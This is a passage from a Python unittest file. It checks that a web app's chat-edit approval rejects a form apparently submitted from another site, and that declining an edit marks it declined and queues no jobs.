        self.assertIn(html.escape(fleur.CHAT_EDIT_UNDONE), self.page())

    def test_not_now_and_a_form_from_elsewhere_change_nothing(self):
        stored = self.classpass()
        self.answered(stored)
        answer = self.client.post("/chat/edit/approve", content=urlencode({"edit": stored.id,
                                  "fingerprint": stored.fingerprint}), headers=self.form)  # fmt: skip
        self.assertNotEqual(answer.status_code, 303)
        self.assertEqual(self.edits.get(stored.id).state, "waiting")
        self.post("/chat/edit/decline", {"edit": stored.id, "fingerprint": stored.fingerprint})
        self.assertEqual(self.edits.get(stored.id).state, "declined")
        self.assertIn(html.escape(fleur.CHAT_EDIT_DECLINED), self.page())
        self.assertEqual(self.book.jobs(5), [])


if __name__ == "__main__":
    unittest.main()
